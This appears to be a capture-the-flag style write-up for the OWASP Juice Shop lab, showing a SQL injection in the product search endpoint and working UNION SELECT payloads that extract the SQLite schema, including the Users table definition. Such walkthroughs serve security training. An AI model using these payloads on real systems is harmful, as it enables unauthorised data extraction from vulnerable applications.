# Exfiltrate the entire DB schema definition via SQL Injection

## Vulnerability Analysis

The application contains a SQL Injection vulnerability in the product search functionality. The `q` parameter in the `/rest/products/search` endpoint is not properly sanitized, allowing an attacker to inject arbitrary SQL commands.

### Steps to Reproduce

1.  Navigate to the application or use `curl` to send a request to the search API.
2.  Inject a single quote `'` into the `q` parameter.
    *   URL: `http://juice-shop:3000/rest/products/search?q='`
    *   Result: The application handles it gracefully (returns empty list).
3.  Inject a payload to break the query syntax: `'))`.
    *   URL: `http://juice-shop:3000/rest/products/search?q='))`
    *   Result: The server returns a 500 error with the message `SQLITE_ERROR: near ")": syntax error`.
    *   This confirms the database is **SQLite** and the query structure involves parentheses.

## Exploitation

To exfiltrate the database schema, we can use a `UNION SELECT` attack to retrieve data from the `sqlite_master` table, which contains the schema definitions for all tables.

### 1. Determine Number of Columns

By injecting `UNION SELECT` statements with varying numbers of columns, we determined that the original query returns **9 columns**.

Payload: `')) UNION SELECT 1,2,3,4,5,6,7,8,9--`

### 2. Exfiltrate Schema

We attempted to select the `sql` column from `sqlite_master`. However, selecting the raw `sql` content caused server errors (likely due to special characters breaking the JSON response). To bypass this, we encoded the `sql` column using the `hex()` function.

**Payload:**
```sql
')) UNION SELECT '1', tbl_name, hex(sql), '4', '5', '6', '7', '8', '9' FROM sqlite_master--
```

**URL Encoded Payload:**
`%27%29%29+UNION+SELECT+%271%27%2C+tbl_name%2C+hex%28sql%29%2C+%274%27%2C+%275%27%2C+%276%27%2C+%277%27%2C+%278%27%2C+%279%27+FROM+sqlite_master--`

### 3. Decoded Schema

The application returned the table names and the hex-encoded schema definitions in the search results. Decoding the hex values revealed the full schema for all tables.

**Example Extracted Schema (Users table):**
```sql
CREATE TABLE `Users` (`id` INTEGER PRIMARY KEY AUTOINCREMENT, `username` VARCHAR(255) DEFAULT '', `email` VARCHAR(255) UNIQUE, `password` VARCHAR(255), `role` VARCHAR(255) DEFAULT 'customer', `deluxeToken` VARCHAR(255) DEFAULT '', `lastLoginIp` VARCHAR(255) DEFAULT '0.0.0.0', `profileImage` VARCHAR(255) DEFAULT '/assets/public/images/uploads/default.svg', `totpSecret` VARCHAR(255) DEFAULT '', `isActive` TINYINT(1) DEFAULT 1, `createdAt` DATETIME NOT NULL, `updatedAt` DATETIME NOT NULL, `deletedAt` DATETIME)
```

**List of Tables Found:**
*   Addresses
*   BasketItems
*   Baskets
*   Captchas
*   Cards
*   Challenges
*   Complaints
*   Deliveries
*   Feedbacks
*   Hints
*   ImageCaptchas
*   Memories
*   PrivacyRequests
*   Products
*   Quantities
*   Recycles
*   SecurityAnswers
*   SecurityQuestions
*   Users
*   Wallets
*   sqlite_sequence
